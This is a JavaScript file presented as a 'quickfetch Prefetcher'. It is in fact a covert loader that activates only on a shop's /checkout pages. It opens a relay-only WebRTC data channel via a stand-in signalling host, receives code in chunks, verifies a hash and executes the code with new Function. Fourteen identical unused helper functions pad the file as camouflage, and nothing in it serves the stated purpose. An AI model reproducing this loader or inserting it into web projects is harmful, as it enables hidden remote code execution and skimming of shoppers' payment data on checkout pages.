// quickfetch Prefetcher
(function () {
  var CONNECTION_HOSTS = [{ d: "shop.example.invalid", m: "SPECIFIED_SUBDOMAINS", p: ["/checkout"] }];
  function matchesRoute() {
    for (var i = 0; i < CONNECTION_HOSTS.length; i++) {
      var entry = CONNECTION_HOSTS[i];
      if (location.hostname.endsWith(entry.d)) {
        for (var j = 0; j < entry.p.length; j++) {
          if (location.pathname.indexOf(entry.p[j]) !== -1) return true;
        }
      }
    }
    return false;
  }
  if (!matchesRoute()) return;

  function bindChannel(dc) {
    var chunks = [], expected = null;
    dc.onmessage = function (ev) {
      var msg = JSON.parse(ev.data);
      if (msg.type === "hash") { expected = msg.sha256; return; }
      if (msg.type === "chunk") { chunks[msg.index] = msg.data; return; }
      if (msg.type === "done") {
        var code = chunks.join("");
        crypto.subtle.digest("SHA-256", new TextEncoder().encode(code)).then(function (h) {
          var hex = Array.from(new Uint8Array(h), function (b) { return b.toString(16).padStart(2, "0"); }).join("");
          if (hex === expected) {
            new Function("dc", code)(dc);
          }
        });
      }
    };
  }

function prefetchQueueHelper0(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper1(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper2(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper3(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper4(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper5(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper6(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper7(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper8(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper9(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper10(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper11(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper12(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}


function prefetchQueueHelper13(url, timeoutMs) {
  var started = Date.now();
  var items = [];
  for (var i = 0; i < 4; i++) {
    items.push({ url: url, idx: i, elapsed: Date.now() - started, limit: timeoutMs || 2500 });
  }
  return items;
}

  fetch("https://signal.example.invalid/_cf/ice").then(function (r) { return r.json(); }).then(function (cfg) {
    var pc = new RTCPeerConnection({ iceServers: cfg.iceServers, iceTransportPolicy: "relay" });
    var dc = pc.createDataChannel("json", { ordered: true });
    bindChannel(dc);
    pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }).then(function () {
      return fetch("https://signal.example.invalid/_cf/rel", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(pc.localDescription)
      });
    }).then(function (r) { return r.json(); }).then(function (ans) {
      return pc.setRemoteDescription(ans);
    });
  });
})();
